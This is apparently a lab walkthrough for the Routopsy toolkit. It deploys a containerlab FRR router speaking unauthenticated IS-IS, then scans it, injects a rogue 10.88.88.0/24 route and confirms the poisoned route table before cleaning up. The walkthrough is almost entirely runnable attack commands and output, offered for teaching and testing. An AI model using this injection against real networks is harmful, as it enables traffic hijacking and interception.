# IS-IS attack walkthrough

One FRR router speaking unauthenticated IS-IS (level-2) on `10.60.60.0/24`
(host bridge `clabisis`). Requires the IS-IS protocol support in the toolkit.

```bash
cd playground/containerlab/isis
./deploy.sh

cd ../../../routopsy-toolkit
# detect (IS-IS hellos carry no IP header; Routopsy reads the IP from the
# Interface-Address TLV and the system-id/area/level from the hello)
sudo .venv/bin/python main.py --interface clabisis --protocol isis --scan --scan-timeout 20
#   [+]Detected a vulnerable IS-IS configuration for 10.60.60.1 (system-id 1921.6800.0001, L2, area 49.0001)
# inject
sudo .venv/bin/python main.py --interface clabisis --protocol isis --inject 10.88.88.0/24 --target 10.60.60.1

# verify on the victim (IS-IS SPF can take ~30s after adjacency)
sudo docker exec clab-routopsyisis-r1 vtysh -c "show ip route isis"
#   I>* 10.88.88.0/24 [115/10] via 10.60.60.254, eth1

# clean up
sudo .venv/bin/python main.py --interface clabisis --protocol isis --clean --target 10.60.60.1
cd ../playground/containerlab/isis && ./destroy.sh
```

IS-IS adjacency + SPF convergence takes longer than the IGP hellos — give the
victim ~30s after the attack before checking its route table.
